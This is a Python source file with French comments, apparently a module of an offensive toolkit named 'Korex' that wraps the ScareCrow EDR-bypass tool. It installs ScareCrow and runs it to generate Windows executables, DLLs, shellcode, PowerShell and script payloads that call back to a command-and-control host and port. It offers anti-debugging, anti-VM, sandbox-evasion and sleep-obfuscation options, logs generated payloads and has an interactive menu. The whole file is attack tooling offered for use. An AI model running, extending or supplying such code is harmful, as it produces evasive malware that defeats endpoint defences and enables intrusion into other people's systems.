#!/usr/bin/env python3
# Korex - ScareCrow Wrapper
# https://github.com/optiv/ScareCrow
# Générateur de payloads pour contourner EDR

import os
import sys
import json
import subprocess
import shutil
import tempfile
from typing import Dict, List, Optional, Tuple, Any
from pathlib import Path

# Ajouter le chemin Korex
KOREX_PATH = "/usr/share/korex"
if os.path.exists(KOREX_PATH):
    sys.path.insert(0, KOREX_PATH)

try:
    from utils.ascii_art import print_success, print_error, print_info, print_warning
    from utils.helpers import get_timestamp, ensure_dir, random_string, validate_ip, validate_port
    from utils.subprocess_wrapper import safe_subprocess, run_command
except ImportError:
    # Fallback
    def print_success(msg): print(f"✅ {msg}")
    def print_error(msg): print(f"❌ {msg}")
    def print_info(msg): print(f"ℹ️ {msg}")
    def print_warning(msg): print(f"⚠️ {msg}")
    def get_timestamp(): 
        from datetime import datetime
        return datetime.now().strftime("%Y%m%d_%H%M%S")
    def ensure_dir(path): 
        os.makedirs(path, exist_ok=True)
        return path
    def random_string(l=8): 
        import random, string
        return ''.join(random.choices(string.ascii_letters + string.digits, k=l))
    def validate_ip(ip): return True
    def validate_port(p): return True

class ScareCrowWrapper:
    """
    Wrapper pour ScareCrow
    Générateur de payloads pour contourner EDR
    """
    
    def __init__(self):
        """Initialise le wrapper ScareCrow"""
        self.name = "ScareCrow"
        self.description = "EDR bypass payload generator"
        
        # Chemins
        self.install_path = "/opt/korex-tools/ScareCrow"
        self.binary = f"{self.install_path}/ScareCrow"
        self.config_dir = "/etc/korex/scarecrow"
        self.data_dir = "/usr/share/korex/data/scarecrow"
        self.output_dir = f"{self.data_dir}/payloads"
        self.logs_dir = f"{self.data_dir}/logs"
        
        # État
        self.installed = self.check_installation()
        
        # Types de payloads supportés
        self.payload_types = {
            "binary": "Windows PE executable",
            "dll": "Windows DLL",
            "shellcode": "Raw shellcode",
            "powershell": "PowerShell script",
            "cscript": "CScript script",
            "wmic": "WMIC command"
        }
        
        # Techniques d'évasion
        self.evasion_techniques = {
            "antidebug": "Anti-debugging techniques",
            "antivm": "Anti-VM detection",
            "sleep": "Sleep obfuscation",
            "sandbox": "Sandbox evasion",
            "loader": "Custom loader"
        }
        
        # Statistiques
        self.stats = {
            "total_generated": 0,
            "binary": 0,
            "dll": 0,
            "shellcode": 0,
            "powershell": 0
        }
        
        # Créer les répertoires
        ensure_dir(self.config_dir)
        ensure_dir(self.data_dir)
        ensure_dir(self.output_dir)
        ensure_dir(self.logs_dir)
    
    def check_installation(self) -> bool:
        """
        Vérifie si ScareCrow est installé
        
        Returns:
            bool: True si installé
        """
        if os.path.exists(self.binary) and os.access(self.binary, os.X_OK):
            print_success("ScareCrow détecté")
            return True
        
        # Chercher dans le PATH
        if shutil.which("ScareCrow"):
            self.binary = shutil.which("ScareCrow")
            print_success("ScareCrow détecté dans le PATH")
            return True
        
        print_warning("ScareCrow non trouvé")
        return False
    
    def install(self) -> bool:
        """
        Installe ScareCrow automatiquement
        
        Returns:
            bool: True si installation réussie
        """
        print_info("Installation de ScareCrow...")
        
        try:
            # Cloner le dépôt
            cmd = f"git clone https://github.com/optiv/ScareCrow.git {self.install_path}"
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            
            if result.returncode != 0:
                print_error(f"Git clone échoué: {result.stderr}")
                return False
            
            # Installer Go si nécessaire
            if not shutil.which("go"):
                print_info("Installation de Go...")
                subprocess.run("sudo apt install -y golang-go", shell=True)
            
            # Compiler ScareCrow
            print_info("Compilation de ScareCrow...")
            cmd = f"cd {self.install_path} && go build ScareCrow.go"
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            
            if result.returncode == 0:
                # Rendre le binaire exécutable
                if os.path.exists(f"{self.install_path}/ScareCrow"):
                    shutil.move(f"{self.install_path}/ScareCrow", self.binary)
                    os.chmod(self.binary, 0o755)
                
                self.installed = True
                print_success("ScareCrow installé avec succès")
                return True
            else:
                print_error(f"Échec compilation: {result.stderr}")
                return False
                
        except Exception as e:
            print_error(f"Erreur installation: {e}")
            return False
    
    def generate_payload(self,
                         payload_type: str,
                         lhost: str,
                         lport: int,
                         output_file: Optional[str] = None,
                         domain: Optional[str] = None,
                         technique: str = "standard",
                         windows_version: str = "10",
                         architecture: str = "x64",
                         verbose: bool = False) -> Optional[str]:
        """
        Génère un payload avec ScareCrow
        
        Args:
            payload_type: Type de payload (binary, dll, shellcode, powershell)
            lhost: IP du listener
            lport: Port du listener
            output_file: Fichier de sortie (optionnel)
            domain: Domaine pour la signature
            technique: Technique d'évasion
            windows_version: Version Windows cible
            architecture: Architecture (x86, x64)
            verbose: Mode verbeux
            
        Returns:
            Optional[str]: Chemin du fichier généré
        """
        if not self.installed:
            print_error("ScareCrow n'est pas installé")
            return None
        
        if payload_type not in self.payload_types:
            print_error(f"Type de payload invalide: {payload_type}")
            print_info(f"Types disponibles: {', '.join(self.payload_types.keys())}")
            return None
        
        if not validate_ip(lhost):
            print_warning(f"IP {lhost} peut être invalide")
        
        if not validate_port(lport):
            print_error(f"Port {lport} invalide")
            return None
        
        # Générer un nom de fichier
        if not output_file:
            timestamp = get_timestamp()
            rand = random_string(6)
            extension = {
                "binary": "exe",
                "dll": "dll",
                "shellcode": "bin",
                "powershell": "ps1",
                "cscript": "vbs",
                "wmic": "txt"
            }.get(payload_type, "bin")
            
            filename = f"scarecrow_{payload_type}_{timestamp}_{rand}.{extension}"
            output_file = f"{self.output_dir}/{filename}"
        
        print_info(f"Génération payload {payload_type}...")
        print_info(f"C2: {lhost}:{lport}")
        
        try:
            # Construire la commande
            cmd = [self.binary]
            
            # Options obligatoires
            cmd.extend(["-I", payload_type.upper()])
            cmd.extend(["-O", output_file])
            cmd.extend(["-L", lhost])
            cmd.extend(["-P", str(lport)])
            
            # Domaine optionnel
            if domain:
                cmd.extend(["-Domain", domain])
            
            # Architecture
            if architecture:
                cmd.extend(["-Arch", architecture])
            
            # Windows version
            if windows_version:
                cmd.extend(["-OS", windows_version])
            
            # Technique d'évasion
            if technique == "antidebug":
                cmd.append("-AntiDebug")
            elif technique == "antivm":
                cmd.append("-AntiVM")
            elif technique == "sandbox":
                cmd.append("-Sandbox")
            elif technique == "sleep":
                cmd.extend(["-Sleep", "5000"])
            
            # Mode verbeux
            if verbose:
                cmd.append("-Verbose")
            
            # Exécuter
            result = safe_subprocess(
                cmd,
                timeout=120,  # 2 minutes max
                capture_output=True
            )
            
            if result.returncode == 0 and os.path.exists(output_file):
                file_size = os.path.getsize(output_file)
                print_success(f"Payload généré: {output_file} ({file_size} bytes)")
                
                # Mettre à jour les stats
                self.stats["total_generated"] += 1
                self.stats[payload_type] = self.stats.get(payload_type, 0) + 1
                
                # Sauvegarder les métadonnées
                self._save_metadata(payload_type, lhost, lport, output_file, result.stdout)
                
                return output_file
            else:
                print_error(f"Échec génération: {result.stderr}")
                
                # Sauvegarder l'erreur
                self._save_error(payload_type, lhost, lport, result.stderr)
                
                return None
                
        except Exception as e:
            print_error(f"Erreur: {e}")
            return None
    
    def _save_metadata(self, payload_type: str, lhost: str, lport: int,
                       output_file: str, output: str):
        """Sauvegarde les métadonnées du payload"""
        meta_file = f"{self.logs_dir}/payload_{get_timestamp()}.json"
        
        metadata = {
            "timestamp": get_timestamp(),
            "payload_type": payload_type,
            "lhost": lhost,
            "lport": lport,
            "output_file": output_file,
            "file_size": os.path.getsize(output_file),
            "output_preview": output[:500] if output else ""
        }
        
        with open(meta_file, 'w') as f:
            json.dump(metadata, f, indent=2)
    
    def _save_error(self, payload_type: str, lhost: str, lport: int, error: str):
        """Sauvegarde une erreur de génération"""
        error_file = f"{self.logs_dir}/error_{get_timestamp()}.log"
        
        with open(error_file, 'w') as f:
            f.write(f"Timestamp: {get_timestamp()}\n")
            f.write(f"Type: {payload_type}\n")
            f.write(f"C2: {lhost}:{lport}\n")
            f.write(f"Error: {error}\n")
    
    def generate_binary(self, lhost: str, lport: int, domain: Optional[str] = None) -> Optional[str]:
        """Génère un binaire Windows"""
        return self.generate_payload("binary", lhost, lport, domain=domain)
    
    def generate_dll(self, lhost: str, lport: int, domain: Optional[str] = None) -> Optional[str]:
        """Génère une DLL Windows"""
        return self.generate_payload("dll", lhost, lport, domain=domain)
    
    def generate_shellcode(self, lhost: str, lport: int) -> Optional[str]:
        """Génère du shellcode brut"""
        return self.generate_payload("shellcode", lhost, lport)
    
    def generate_powershell(self, lhost: str, lport: int) -> Optional[str]:
        """Génère un script PowerShell"""
        return self.generate_payload("powershell", lhost, lport)
    
    def get_payload_types(self) -> Dict[str, str]:
        """Retourne les types de payloads disponibles"""
        return self.payload_types
    
    def get_evasion_techniques(self) -> Dict[str, str]:
        """Retourne les techniques d'évasion"""
        return self.evasion_techniques
    
    def get_stats(self) -> Dict:
        """Retourne les statistiques"""
        return self.stats
    
    def display_menu(self):
        """Affiche le menu interactif"""
        print_info("""
╔═══════════════════════════════════════════════╗
║              SCARECROW WRAPPER                ║
╠═══════════════════════════════════════════════╣
║                                               ║
║  [1] Générer un binaire Windows               ║
║  [2] Générer une DLL Windows                  ║
║  [3] Générer du shellcode                     ║
║  [4] Générer un script PowerShell             ║
║  [5] Génération avancée                       ║
║  [6] Voir les types de payloads               ║
║  [7] Voir les techniques d'évasion            ║
║  [8] Statistiques                             ║
║  [9] Installer ScareCrow                      ║
║  [0] Quitter                                  ║
║                                               ║
╚═══════════════════════════════════════════════╝
        """)
        
        choice = input("Choix: ").strip()
        
        if choice == "1":
            lhost = input("LHOST: ").strip()
            lport = int(input("LPORT: ").strip())
            domain = input("Domaine (optionnel): ").strip() or None
            self.generate_binary(lhost, lport, domain)
        
        elif choice == "2":
            lhost = input("LHOST: ").strip()
            lport = int(input("LPORT: ").strip())
            domain = input("Domaine (optionnel): ").strip() or None
            self.generate_dll(lhost, lport, domain)
        
        elif choice == "3":
            lhost = input("LHOST: ").strip()
            lport = int(input("LPORT: ").strip())
            self.generate_shellcode(lhost, lport)
        
        elif choice == "4":
            lhost = input("LHOST: ").strip()
            lport = int(input("LPORT: ").strip())
            self.generate_powershell(lhost, lport)
        
        elif choice == "5":
            print_info("Types disponibles: binary, dll, shellcode, powershell, cscript, wmic")
            ptype = input("Type: ").strip()
            lhost = input("LHOST: ").strip()
            lport = int(input("LPORT: ").strip())
            domain = input("Domaine (optionnel): ").strip() or None
            technique = input("Technique (standard/antidebug/antivm/sandbox): ").strip() or "standard"
            
            self.generate_payload(ptype, lhost, lport, domain=domain, technique=technique)
        
        elif choice == "6":
            types = self.get_payload_types()
            print_info("\nTypes de payloads:")
            for t, desc in types.items():
                print(f"  {t}: {desc}")
        
        elif choice == "7":
            techniques = self.get_evasion_techniques()
            print_info("\nTechniques d'évasion:")
            for t, desc in techniques.items():
                print(f"  {t}: {desc}")
        
        elif choice == "8":
            stats = self.get_stats()
            print_info("\nStatistiques:")
            for key, value in stats.items():
                print(f"  {key}: {value}")
        
        elif choice == "9" and not self.installed:
            self.install()


# Point d'entrée pour test
if __name__ == "__main__":
    scarecrow = ScareCrowWrapper()
    scarecrow.display_menu()